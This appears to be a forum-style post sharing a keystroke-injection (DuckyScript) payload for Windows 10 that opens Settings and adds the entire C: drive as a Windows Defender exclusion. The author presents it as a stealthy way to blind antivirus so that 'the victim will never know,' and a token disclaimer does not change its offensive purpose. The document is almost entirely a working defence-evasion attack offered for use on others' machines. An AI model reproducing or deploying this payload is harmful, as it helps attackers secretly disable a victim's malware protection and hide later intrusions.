There are so many payloads out there that claim they disable Windows Defender but none come anywhere close. I have tested this and I can say with 100% confidence that this works. It works by telling Defender to ignore the C: drive. Honestly, this is is better than just disabling Defender because Windows alerts the user when Defender is off, this way the victim will never know. As long as programs are stored on the C: drive Defender won't detect them.
```
REM AUTHOR: Eddie Devine
REM TARGET: Windows 10
REM DESCRIPTION: Disables Windows Defender by telling it to ignore the C Drive.
REM DO NOT USE THIS SCRIPT FOR HARMFUL OR ILLEGAL PURPOSES

DELAY 1000
CONTROL ESCAPE
DELAY 500
STRING Settings
DELAY 500
ENTER
DELAY 300
TAB
DOWN
DOWN
DOWN
ENTER
DELAY 500
TAB
DOWN
DOWN
ENTER
DELAY 500
TAB
TAB
ENTER
DELAY 500
TAB
TAB
TAB
TAB
ENTER
DELAY 500
TAB
TAB
TAB
TAB
TAB
TAB
TAB
ENTER
DELAY 500
ENTER
DELAY 500
DOWN
ENTER
DELAY 500
STRING C:
TAB
ENTER
DELAY 500
ALT y
DELAY 500
ALT F4
DELAY 100
ALT F4
```